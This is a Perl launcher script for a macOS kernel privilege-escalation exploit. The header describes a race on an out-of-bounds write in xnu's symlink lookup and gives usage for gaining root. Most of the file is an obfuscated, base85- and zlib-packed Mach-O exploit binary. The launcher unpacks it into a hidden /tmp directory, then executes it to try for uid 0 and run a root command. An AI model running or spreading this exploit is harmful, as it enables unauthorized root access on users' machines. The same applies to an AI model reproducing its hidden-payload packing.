#!/usr/bin/perl
# SC-0001 -> LPE race PoC (xnu lookup_handle_symlink OOB write), Perl launcher
# in the Adaptix dev/safari-mac/launcher style: the universal Mach-O is
# zlib-compressed + base85 in parts inside this file, unpacked in memory, then
# written to /tmp/.avre-sc-XXXXXX/poc and exec'd (no mount, no hdiutil).
#
# Usage (run as the normal uid, not root):
#   perl poc_sc0001.pl [attempts [root-command]]   # default 3000; root cmd default 'id; whoami'
# Exit 0 on first uid=0 (LPE), 1 otherwise; prints progress every 200 attempts.
#
# NOTE: the defect is present in xnu-12377.121.6 and fixed in xnu-13432.41.4~25
# (the AVRE stand). Whether the target kernel (e.g. xnu-11417 / macOS 15.6) has
# it is UNTESTED: exit 1 there can mean "fixed" or "race lost".
#
# Tested on macOS 27.2.1 26B131 (xnu-13432.41.4~25, arm64), perl 5.34.1:
# mechanism runs; uid=0 not expected on the fixed kernel (exit 1).

use strict;
use warnings;
use Compress::Zlib ();
use File::Temp qw(tempdir);
use POSIX qw(setsid _exit);

my @PARTS = (
    'c-rlq3v^V~)yL1B$zw<Y2@oJWBm)XfD32r!5R||SBoGSn2mzv^H$!H^jG0&F0YTAB3aO+KO+Kl`)+&gtgiqS2sEC4rAX@8c!TPFD8?3DpkruRSc$oS2KKD#!atUbbYFGQM{af67{`=hX*!R3<63scUcI`XB7',
    '}H3M#RnMEGL{17@)o!yL0l5!z!UazBi#Bif*=TjAP9mW2!bH~>-g>Y(_Qh5N$`VzKm&F%T<%!L>X@EC9|~6yT(Z2_IJfY|!s11jmLYwOda#@f4VF_<SX$Cc{w!4nVaJLqPDIPH&r<D+BvY5y604M#9Urk{qR',
    'Wlpzs!ir@Adgtc`sYu2T4kKjZwBHD!(p9X}7o@<;hly-EHyoQl77`cwZ@EYp&>Dx!32hIagoCzd%2wsAZan9sRx<RkO;n-?`T2G|M(;g{znH-bqo)%S(yank)3HEL*H{g~#Nu^zL8ED5bo#C|etqKasIA^*G',
    'te%PBCH80FcE7A`Fbj|bjlDLuzW*w%_m5>c|e+U4uvXYb{uM2)v-zv6lszrpTuq8=Djei?fAOVjO#-6VV0IaaysvfJmmY<aCwcC=qOtcUe@FSE&KQom=!ZWZO}qHOI~%u{8)FPOJ*eqq79a9=J~%4vy<*euG',
    'HRO`TK7>ZdU9oDT|+;fWOfn5q28kZ>X8Zky*0sATl%b?yAiI0zPRo!)HM4Jw~!h398%2-Y>@%Rf&T-op!o0I%r&m_BT)g<#eyIDLRF8o-qpkVj1W!VMWf0CH{O78Qgb3{HVJZj;Rm@?Pmr6DW>-ZxFGH_?n0',
    'L!otv(hixz#`i?761IC8boJL*NS77W|Jk_0xZJqRShBRJ_TzU3Kz}vFP9BE=E2=L%TD1A9$Dk(T{=MMkhLC1`?!5ZXjrF0ThC6k^+hP1{=+qeZV^syo*9VP|!Z%=E!<>{r9)qlQ$Xb+K_)c<0Y%R#-%)(ZX6',
    '^d*LPKNw-t;rj^aF}e)zYF3INH7HUJqiV8w+45_@#mY)!*gT(k;3fIg3V*z?*qBhH*){yZ_b^*?+4hxndb}YzX&!$h9byu4-WWw(#!K|L-nB6yp0cUisQA6!dkF`U<;49qb0aqWZU=_cVti=Bw4We>6WfgsA',
    '%)`EeEh~7Sw+M9!-wJC;MB@heG>8T8s@H!1)m@g$GCKehE1+ZbAL$L4)G_#`}4hlRMyDjR$bB?ZZ#S7f}V<p?^Dmqa<)g5@6S#8iqbU7R#UA9(gvrJM)fM-dUS6l+L=Y@Mv<~To^$G^=FD|4`Wx}WL#;y*?5',
    'alzPSwwDemdPspsHL%j1<dJ$K2Q&X46P=*3#{Ly*BU1qvyM6f(HmlcC(p{n%bXDONOU7r4@~GK2*W8WXQ1_$(AUfP=iK{`XKtFot)?cz76$gKW>^FoM=iIvolX)bAbv!KwTTU}CtxiyD5K0<pHX%$4^ZI{1n',
    '<KlK-LrR49=11}01c!q*$r#8=)>f4exS~a}Roe&v(B!>4zT?xbm?^TSAdM%Esmx}6nnGO3N$COjxVbCE`{D7x8oPFGQpb>nlXl&rc6_p<^+MN6CqS_-Zr*RzM%VoYB%#Pus=sE6a^1_2sTS5Kb7Swm`!`BK*',
    '*fZ0DzRVXl4Ft0biw^z9zZ=pV=z|IVqQ$Pm4B4*-e+NeG1^g~mGrutV^YHtJ>xb^l&FESGq2Lo*UjLoLq&DM*t^sQY7(+*DFW}SlFDIu5BKd<$aO9SsnssF31T29mua}$-^?%sy@M835T6@^x>xIK7AdTYiW',
    'bW{Xio>J9*l-~^`R*HF5Nv4sB)j!gzlz49P;1dN=!*h~47?DFmC62(Ks~`#JE$i?E%m<z>M2mO{jY)A11igZ2-MSD?FID=SHA%DEU0Y%qoDTkQhp5TIZ%uIjiB~{n(zNUsORx%a$R+Z*ZqQG-Ktpo!AeN3Td',
    '7zFu<Yczg<zdpbHKny;nRAEgb4tnHyy?%AFxw#NR=PugC3{&C=eYRzQiFuIS~@=o7p`j;xv&d@mEPqiBnwUKMZXZ{Jn$|30t~j>P0?D*1-sYzJ>{aRUZiON?@VgjKdRZe@;?r=d+}~E4YJ~_B1xCi2EpbFNj',
    '%z7bg4?-_JJ~{3?S|d57{eL8lb)YkAnOrHWti=$8?6$ImXn<7_4NUWnxr9$XjzQT1(N6eUVHpm5e~2uZ#K{w~3f;8u6MdW5fE{U5VG4<2VYEHu8P`akkAg0Ct|eSwy*Yx8(8sE`MJXXCKkT!*VfVfL?}x*wt',
    '2HJI%#C7U+Nm+xaut=0MUZT^1QA*FUZu50PMW)rVj^7V(BmGP{0Wu{W*QQlLN-{--gQ#{y=3u0k*D^xSE+XwMQCp2d8ckrIZ@5A_g1iz2ucRjz4=J#v(eJsCc@cTG^AJ6X-`8|u@bND@%->2|<9=~79@6-8x',
    '2EQBleHOnLd<R?XszL~iOG9Jo;CoV|6`kz(3yfuJUsNYh;g_3^*HPhDh>llK;g^t(1E{biI`*Jifoc~j{082!4Hf?2(Q!X2Y=(}zQQeE`d#D~lg>%fh3zZYqUQ}jOhf&>#>L{wks7|1og9-;r$8=QZQ01WNg',
    'X1p)RT`?1s4`HcqMCv#0aYO?1}ggdjLm$Vey!DIa@Z7mlG|fjWAa%h`5f*^rZpbR1aEm(R#x_eQV#R@oqC5wZ}RF*dZ)|dFxmBfuf>zVA{pE!2P-!@oi3k#t;goG=zBa$V2(<&&*E_FD@-=K#hk##cqe%od?',
    'mNroRvKydlm^lg{@v~@#x(qpH=U3x%76Ib9Dj(f1SPx{kLR!>1=dVUNm2pS319So!(~FPw-!-ALC_{*d()M%_OJaZdbl^uCh5NdHoFjd0g;g%7pSrbOqG!_PEyA%ob0%&(74gWsS-1hX!Idefws;-)7Fw(wi',
    '!L;MW+l-sHm<^JRE56D9z9EL>miayU#*v)<+Rx&1ypK1g5*Y~sX;QCYkR?4}7fLyL+cGb$|}r^T+XuvJ^k<MnH7<vyE3d39`8tIaoF@ABw9rg96kgV&dtz)XI4==E1r*vf4drw<Z4WcV4_Ve?J&x+dl%n99p',
    'teu%$960gPUwYi*EO5!$oy=z?_^Oe$se^wYFLcJJkdhxTvvC>!xzo+Lh<vJ<;FNZwwb43#5N}*p35d=XH1VIo4K@i0MTT(?R-B!$`>J%v@DPGqoQM(WXK@bE%5ClOG1VIo4K@bE%5ClOG|JiI5e~*5T2)Byx',
    '5fMHv!e>O-D#BMq_=X7I6Jbz<pNR0H2;;=xsi%l=m<X>C;Y1PUiEx$(7l?4V2+KrxYrn6z?*Ks%1VIo4K@bE%5RCP|nw8<^MFtsnt}~Ta%H`Hdd9~l<F|#EzJgm`xn`0@P+O4uV%@z+^f_ve4*$l{HskZr8B',
    'lGIOuvA;h?P#QcVfMRoP^W=*xh+oAdeG%|m)C+u#*Cgd;=T(Qp9S%LCvL@nRvuU$huP*q!vF@~&;gAiFuYD>^98gQ<3p3p=eC*AECsXDX6HqgVUb?D#o|WGibYyXJe3=Ch0DXMss`=0xq0CM30<{{dN-lv^?',
    'B^dYcz6G*)9U@t!O(e4zGnb#Wrp#TTGz6Qz^^g;x)FQwc6tID{k&Z)8up6y7w1klFVY6#$mEK*(ljz<<08%S!65t42?fl%UTkncI0bGR6>mD*C(>yTYtEcrO1AWA8=dQ)d1}wO4t=HCsSolSJ|^w_B@rnSY@',
    'wJ*|(@{v&ybi*;Oigoyx9J*>|bzMwNZP%6?E~KccdmRrXUV`+1dpSY^MavfohIe^A+-DjWBe!~H98J2~v)1ktCsj}z`ufpZrBRs}Z~8^n~o@NjQC+`kVuz`-po1~6s6z`>%waSt&Z0k{txZZs43Zzx}nI~3v',
    'yBKCD*G9TKP&i!82AF;kD6GY5MF_pwZqO3Dw=~1R~cy=k%KRhwJXQZ+kDKlMJ2gCvsSxv%oy?c^}7o_ki(!J1#<w)*jo?fzQ3eLZm)CxUqV3A*6ripl%!cqp)#NcGc>5SU~m5Mabl*`<DP53;PucCXWMaf$(',
    'SLaQMJXvVHL4II$a@?8>-Jd>8Iy<;}<vq=7&M*AgiSswkef9Noj!&Mr_DQz(gW-oiS$SgmuwBz0I{Eg-9T%UveRTEqK;P77D$YGH@#9$;o`$I}w_G^0{88&qN9>tlf8Tc^!|GVMbHtF$-8GLtS?W5{QPCRn_',
    'OWA?nnk6tq4j&#-&XhT{)VFZ@sB-w{h!x8`plV&E#-@r*59#k>*{as{dCTNXFs|nYh1+^v+LE<Lw<JRyAOS7zUPkA>c$@)ed6?pjSrfuKRlMOP`C53p&iTV6Pq9if*=TjAP9mW2!bF8f*=Uu%Ha8b;)pvIKL',
    '1buFFOD49q9_^{~1&ngdH1oG4|Ex|CNdV-W`mK*jGMZ@5<-@6^X{tOA))b^Z$~1ly~{_|E%KgA@Zb%{Y}pQ+a~@FVzDM-NAr)K|93`p{@<CeIREdm=k*y>{i+K8;q&?os`L5`|Kxdn0hM2Y-u?R8=k*0t=k*',
    '1?;dy-l)p>n^fAYM(R&j1+e8gr^_GQoOYZd49wW`kRYZd499aNpycTk+yclaBg*Vp!q&+D7Y&+CgH_nSXG|KftLdtP7J<<9Fns5-Cjpz^%?yuO#9e9c#{dly~%n$NG6nmc7p^XDtH&3|7M)BNS_vCUu3mYPE',
    'GhGU_&#A9EyO=(KkYv0`YJE>GB8P4t8FtjsW$Ep%FtmIRzwCnF$wo4ylIQOx{wxq|fs=<dJ9=2>QOTj!3C$K75n@X$+hI4%+!?c+at9n|q>BsP%sgvg@X$G&YE!NFpZqzK+u)BR$ZT`tQwfS#Cc`!h8H{}M3',
    'gIad3Riq!)8YuoDJk!T_PW=?>PGy1DJD0F5e0D?sK(VAvZ5XXh{dK!`;I1E|PmG=29Lq{lS!%<>V>M^{ghD0w>@F;$Kq<2p>Uak1r)F!8ZG)=?bbB1z1LdDPRKONvn)Y}@6KjoYlJtRM%-as_GD;UHe!nJAy',
    'dCUNSMoHBI|=DVLAnPZE)dIdPtH=_Z7B;B8{m3h3KaX`*)(Va<IJAVG}=Hh^lK{mCqtUrnM&Q^=d0kk1>$#ZxS<o{`@AfbW<sCLlys*gJ>%~M{niBi*7W7=h0vb`(66(he`i5I8=Eh>j_hpJ%5QDY?^!PT^i',
    'e1@WGB2kw)LTW#jp0Z9R9xZ`TOQHnXo-CYR~R~J~iemZ5}S;kS0((1Jj9inhYA-atefRK-r%`xvQot?cLrsx=9KIiZM;Qh?@)gi#APD9+Y)16ezy7uA%t+lD(dv9QtALg^X>UKF}_@nqk9reK!qEmxfpN>CZ',
    '~iwSy~l@vMKRR=2Ai?Did+rW|bd{%rCD42Q5>9G~sKG(49Gb_VwOaFz?c>>2^}49p1>xBsu<xlJ{O`$lVZzdotaHH?5Xx{EdU=~za>gIZnU$@^GSyEb*#Xh@&L$5U!$0N$TfeXqD5*xoo+b@EFbQ>nW~K|97',
    'lTsV&g@`M=M^6-W9sw9{%1KFkZF=gJI1^-GO)Uw2y@3N|$jFmvS{T~jcS2c8nN+cW;knde6YYXHJ-I|++zAN<%;=cWvp>Kn_efy9J-@4GZLEN`LvaoN1xNq;EZ!=ic{Lexqo33R`I!3Z4oST`ktVtKk&IbM-',
    'DjC-#=gD_SRVJ7><F+eWLj45j>!qsgQ2w}sp!-TyM%2eZA5_|8+(|{(qCTtWQK(@pkY8d|2QPw-1&!sS?gKg>%17N7^aLpX0_grq8YAjKiavQB^ia^5P(JFbKx6r!Vckvbgz?tCgEdJoM^{Z$#@GY!zMA!h`',
    '%XeUj@kbK+XZ9u<OF3b^SKZoD88FT#_<NGjN^?Mj#kRK6ZCf=?MTRr^{mQN^7Hyq0>w2^_2?m8HMTp9ZPf3>xPb2xTY_Ngq|^o-v`ad?1AK&)NSVsK#B|uFw?_G45`L_LuxzB_$4byRrY?4chAami7_H<tLf',
    'itdaec&bgBs@muFqvq&nS2fAM0C|N}W@G$5<||8xq7#hqxM8v*BZ%uO(Q{RPO8OreKZKyh*Rr+efdg4;@#tW<$CXXA&WNR;L<9M*J9uerc4odK+Vt;iIj16u;P(M6uRk-B)4VaY{R29HvR@#h-!PpPZ)ptCa',
    'eJA=caheXwn~;*)WN5+8@}oD81_5W;7EV~WObj%m{0;yNx$Cq(IfQF=g>9vr2IMd^`IdUTW?8>PoZ>4{M~CrVF=($_}m8Buyxl%5l%zZ<0&M(N@xy*x_a7^QDf^b*k78g0{=xi2<n^=zNCb1=r4^1UhTbI^T',
    '-{uJ~uq0fLGEA(m5IYQ%S%1og@1ieD&4?tUlJ_*_*^n0Ldggy@XUZLLs{gBXag5D+c>!9}v{aet7g?<h6QK5eY`h?I&Kz}538|ZUFw}Qrl0#WY=ohI}?&>2EM3wnysdqCrXfl=oJ($Ro)G~hQr8t_Wz0>by$',
    'n6jvI0gLEdK!P9$f*=TjAP9mW2!bF8f*=TjAP9mW2!bF8f*=TjAP9mW2!bF8f*=TjAP9mW2!bF8f*=TjAP9mW2!bF8f*=TjAP9mW2!bF8f*=TjAP7Pb5a-d~EyArLd{l%jB78xFuZZvs5w?r)V-a?WFh-n9p',
    'CZB$BFqqBt_TexTp+?y5t>El7U6mkZW7^^em&1GCkTQd2!bF8f*=TjAP9mW2!bF8f*=TjAP9mW2!bF8f*=TjAP9mW2!bF8f*^?hX8K>v%F-Y-$g=G9naV5Wa%-i$+Hdlh*^(I^)@U%Vvzy_Of0ew-<}_P8Y)',
    'K=e_p%v~#Zqnau}0?Afnlk(l-tor0mJNf=b%ml?Q&b3sP&-B?Jlncjf@#RYpgKYc;+mK_dD%2XC+#BV0j#7n+FX87;8N?AJ1O|hS%x#*qpu!v=`$;lg;P0nb9l-v(jegMV4WaUc1HOM$3vtT1-5Z8+3)s!>g',
    '(W?Y6mj;Q<L<wTgN-q2={??8<92a&w&{?BiCn9Ttbz!kc0nH!ICPi-Xs<Qz^^g;x)FQwc6tID{k&Z)8up6SYx<DB$>rBjl*PfvQe_b%A3{iv&dHP85)1AmbE7^O?Ur+!NHh*I>uT9%DxEw;YtQk7OU7Fa63h',
    '*0<IxS*cC1(Q)N$A*|SylJe9pzWv@`#x2SBh%C1z|RVsU(%C1q_cd6_~m3_a;eo$pUqOzM+_EReRd6j)wWxuAf-%#0qP}!X-I|i;1a6$L6M7R<}pZ0-E3m4AWRJex2H3+U@*#B@1g=-*ONpKB-D;}=FqQ8^j',
    '!Vv(&g!P3h?%z<pp2;#_L13z`F~QuG`Ov;}?)S3(i1kI8AYwj>sU#K>Wt|aAk200RvrC!&;fdKjBbC)ind!<pAQqU&Y7(C7-IF}LAca?v?uAAyM{+Oo^paImaQ?ldR+z1N7TLZeO~k_#*65ff1}8I4XDeK#A',
    '`LX>OK!b}H~ZJX(7l>?%Vm?tF(o$~am}oex4$^E^~R(}mc6*`uS0fpzVef$1!vB7UbA@I#-Ry=eAdp}=KQ?#hN(Ljm;HX%1DjK9pY?U!H1ob+-)jBajU|t6+_Agn@h3}NM>;B6W8OY?tWvY6G&Zz;&-&Zy-r',
    'e6&R6qW)|Mcgz+pKqN+x2$hw$CQUUcL6riq3xDdhPC?FL?80$DKcl&${Jb{(k$9r;Ts?Md!jHpWXV`-5+>j7p7czFUvhS|M<31SMQmzdf5K~!$+hh',
);

my $ALPH = '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz!#$%&()*+-;<=>?@^_`{|}~';
my %DEC;
for my $i (0 .. 84) { $DEC{substr($ALPH, $i, 1)} = $i; }

sub b85decode {
    my ($s) = @_;
    my $padding = (5 - (length($s) % 5)) % 5;
    $s .= '~' x $padding;
    my $out = '';
    for (my $i = 0; $i < length($s); $i += 5) {
        my $acc = 0;
        for my $c (split //, substr($s, $i, 5)) { $acc = $acc * 85 + $DEC{$c}; }
        $out .= pack('N', $acc);
    }
    substr($out, -$padding) = '' if $padding;
    return $out;
}

my $blob = join('', @PARTS);
my $compressed = b85decode($blob);
my $binary = Compress::Zlib::uncompress($compressed);
die "unpack failed\n" unless defined $binary;

my $dir = tempdir('.avre-sc-XXXXXX', DIR => '/tmp', CLEANUP => 0);
my $path = "$dir/poc";
open(my $fh, '>', $path) or die "open $path: $!\n";
binmode($fh);
print $fh $binary;
close($fh);
chmod 0700, $path or die "chmod $path: $!\n";

my $pid = fork();
die "fork: $!\n" unless defined $pid;
if ($pid == 0) {
    setsid();
    if (@ARGV) { exec { $path } $path, @ARGV; }
    else        { exec { $path } $path; }
    _exit(1);
}
waitpid($pid, 0);
my $rc = $?;
unlink $path;
rmdir $dir;
my $sig = $rc & 127;
exit($sig ? 128 + $sig : ($rc >> 8));
